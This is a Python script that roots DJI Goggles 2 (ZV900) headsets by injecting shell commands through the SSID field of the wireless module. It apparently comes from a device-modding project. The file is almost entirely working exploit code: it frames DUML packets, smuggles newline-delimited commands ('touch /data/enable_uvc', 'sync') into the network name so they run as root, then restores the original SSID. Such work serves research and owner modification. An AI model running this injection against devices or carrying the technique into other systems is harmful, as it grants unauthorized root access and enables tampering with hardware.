#!/usr/bin/env python3
"""zv900_ssid_root.py — Goggles 2 (ZV900) persistent root-ADB via SSID injection.

The wireless module (DUML receiver 0x1b) interpolates the network name
unescaped into a shell command when the SSID is set (cmd set 0x07, id 0x08).
A name shaped like `'\\ntouch /data/enable_uvc\\n'` therefore executes as a
root shell command (method credit: GxVRX / Twotoz).

Wire framing (matters — the module reads payload[0] as the name length and
silently ignores the set when it is implausible):

  getSsid (07/07) reply: [status 00][len][name...]
  setSsid (07/08) req:   [len][name...]   len in 1..32

Sequence:

  1. read the original SSID (07/07)
  2. set SSID to `'\\ntouch /data/enable_uvc\\n'` (root shell runs at set time)
  3. set SSID to `'\\nsync\\n'` (flush)
  4. restore the original SSID
  5. verify the restore (07/07)

No flash is written; the only side effects are SSID changes (restored at the
end).  After this, one power-cycle starts the goggles in diagnostic mode
(2ca3:0021, root ADB) — the marker picks the USB mode at boot.
"""

import argparse
import sys
import time

sys.path.insert(0, "/home/lenny/Projekt/OpenDJI/tools/duml")

from duml.client import DumlClient  # noqa: E402
from duml.transport import UsbTransport  # noqa: E402

WIRELESS_MODULE = 0x1B
CMD_GET_SSID = (0x07, 0x07)
CMD_SET_SSID = (0x07, 0x08)
MARKER = "/data/enable_uvc"
MAX_SSID = 32  # bytes; the module's own limit per the GxVRX client


def _name(text: str) -> bytes:
    b = text.encode()
    if not 1 <= len(b) <= MAX_SSID:
        raise SystemExit(f"name {len(b)} B outside the 1..{MAX_SSID} B SSID limit")
    return b


def _frame(name: bytes) -> bytes:
    """setSsid payload: one length byte, then the name."""
    return bytes([len(name)]) + name


def _ssid(client: DumlClient, timeout: float) -> bytes:
    r = client.request(WIRELESS_MODULE, *CMD_GET_SSID, timeout=timeout)
    if r is None or len(r.payload) <= 2:
        raise SystemExit("no usable getSsid (07/07) reply — wrong module/fw or not a ZV900")
    length = r.payload[1]
    return bytes(r.payload[2:2 + length])


def _set_ssid(client: DumlClient, name: bytes, timeout: float) -> None:
    r = client.request(WIRELESS_MODULE, *CMD_SET_SSID, payload=_frame(name), timeout=timeout)
    if r is None:
        raise SystemExit("no reply to setSsid (07/08) — module refused")


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--timeout", type=float, default=2.0)
    ap.add_argument("--dry-run", action="store_true",
                    help="read the SSID and print the planned payloads, write nothing")
    args = ap.parse_args(argv)

    t = UsbTransport.find()
    print(f"# device: {t.describe() if hasattr(t, 'describe') else t}")
    c = DumlClient(t, reply_timeout=args.timeout)

    original = _ssid(c, args.timeout)
    print(f"[*] original SSID: {original!r} ({len(original)} B)")

    inject_touch = _name(f"'\ntouch {MARKER}\n'")
    inject_sync = _name("'\nsync\n'")
    print(f"[*] planned: {_frame(inject_touch)!r} then {_frame(inject_sync)!r} then restore")
    if args.dry_run:
        return 0

    error: BaseException | None = None
    restored_ok = False
    last: bytes | None = None
    try:
        _set_ssid(c, inject_touch, args.timeout)
        time.sleep(0.5)
        _set_ssid(c, inject_sync, args.timeout)
        time.sleep(0.4)
    except BaseException as exc:  # restore even on Ctrl-C / transport error
        error = exc
    finally:
        for _ in range(5):
            try:
                _set_ssid(c, original, args.timeout)
                time.sleep(0.25)
                last = _ssid(c, args.timeout)
                if last == original:
                    restored_ok = True
                    break
            except BaseException:
                pass
            time.sleep(0.4)
    if not restored_ok:
        print(f"[!] SSID did not restore cleanly: {last!r} — set it back manually")
        return 1
    print(f"[+] SSID restored and verified: {original!r}")
    if error is not None:
        print(f"[!] injection failed: {error!r}")
        return 1
    print(f"[+] done: marker {MARKER} written; power-cycle the goggles to enter diagnostic mode")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
